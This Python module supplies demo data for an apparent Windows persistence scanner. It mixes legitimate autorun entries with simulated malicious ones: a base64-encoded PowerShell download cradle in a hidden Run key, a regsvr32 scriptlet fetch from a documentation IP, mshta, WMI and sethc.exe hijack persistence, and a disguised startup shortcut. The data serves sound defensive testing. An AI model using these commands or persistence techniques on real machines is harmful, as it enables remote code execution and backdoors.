"""Dados de demonstração: uma máquina "infectada" simulada.

Mistura entradas legítimas com técnicas reais de persistência, para rodar o
projeto em qualquer SO e para os testes. IPs usam a faixa de documentação
(RFC 5737), então não apontam para ninguém de verdade.
"""
from __future__ import annotations

import base64
from typing import List

from .models import Entry

_PAYLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')"
_ENCODED = base64.b64encode(_PAYLOAD.encode("utf-16-le")).decode()

MS_SIG = {"status": "Valid", "signer": "CN=Microsoft Windows, O=Microsoft Corporation"}
GOOGLE_SIG = {"status": "Valid", "signer": "CN=Google LLC, O=Google LLC"}
UNSIGNED = {"status": "NotSigned", "signer": None}

HKCU_RUN = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
HKLM_RUN = r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
SVC = r"HKLM\SYSTEM\CurrentControlSet\Services"
STARTUP = r"C:\Users\joao\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"


def demo_entries() -> List[Entry]:
    return [
        # ---- Legítimas ----
        Entry("run_key", HKCU_RUN, "OneDrive",
              r'"C:\Users\joao\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background',
              {"exists": True, "signature": {"status": "Valid", "signer": "CN=Microsoft Corporation"}}),
        Entry("run_key", HKLM_RUN, "SecurityHealth",
              r"%windir%\system32\SecurityHealthSystray.exe", {"exists": True, "signature": MS_SIG}),
        Entry("scheduled_task", "\\", "GoogleUpdateTaskMachineCore",
              r'"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe" /c',
              {"exists": True, "signature": GOOGLE_SIG, "state": "Ready"}),
        Entry("service", SVC, "Spooler", r"C:\Windows\System32\spoolsv.exe",
              {"exists": True, "signature": MS_SIG, "account": "LocalSystem"}),
        Entry("service", SVC, "Dnscache", r"C:\Windows\system32\svchost.exe -k NetworkService -p",
              {"exists": True, "signature": MS_SIG, "account": "NT AUTHORITY\\NetworkService"}),
        Entry("winlogon", r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
              "Userinit", r"C:\Windows\system32\userinit.exe,", {"exists": True, "signature": MS_SIG}),
        Entry("winlogon", r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
              "Shell", "explorer.exe", {"exists": True, "signature": MS_SIG}),

        # ---- Suspeitas / maliciosas ----
        Entry("run_key", HKCU_RUN, "WindowsUpdater",
              f"powershell.exe -NoP -W Hidden -ExecutionPolicy Bypass -enc {_ENCODED}",
              {"exists": True, "signature": MS_SIG}),
        Entry("service", SVC, "WinSvcHost", r"C:\Users\Public\Libraries\svchost.exe",
              {"exists": True, "signature": UNSIGNED, "account": "LocalSystem"}),
        Entry("scheduled_task", "\\Microsoft\\Windows\\Maintenance\\", "SystemHealthCheck",
              r'mshta.exe "C:\Users\joao\AppData\Local\Temp\xk7qzpw.hta"',
              {"exists": True, "signature": MS_SIG, "state": "Ready"}),
        Entry("startup_folder", STARTUP, "Fatura_Dezembro.pdf.lnk",
              r'"C:\Users\joao\Downloads\Fatura_Dezembro.pdf.exe"',
              {"exists": False, "lnk": STARTUP + r"\Fatura_Dezembro.pdf.lnk"}),
        Entry("wmi", r"root\subscription\CommandLineEventConsumer", "SCM Updater",
              r"C:\Windows\System32\cmd.exe /c C:\ProgramData\cache\upd.bat",
              {"exists": True, "signature": MS_SIG, "class": "CommandLineEventConsumer"}),
        Entry("ifeo", r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe",
              "sethc.exe", r"C:\Windows\System32\cmd.exe", {"exists": True, "signature": MS_SIG}),
        Entry("run_key", HKLM_RUN, "AdobeSync",
              r'regsvr32.exe /s /n /u /i:http://203.0.113.77/file.sct scrobj.dll',
              {"exists": True, "signature": MS_SIG}),
        Entry("service", SVC, "VendorAgent", r"C:\Program Files\Vendor Tools\agent service.exe",
              {"exists": True, "signature": {"status": "Valid", "signer": "CN=Vendor Inc"}}),
    ]
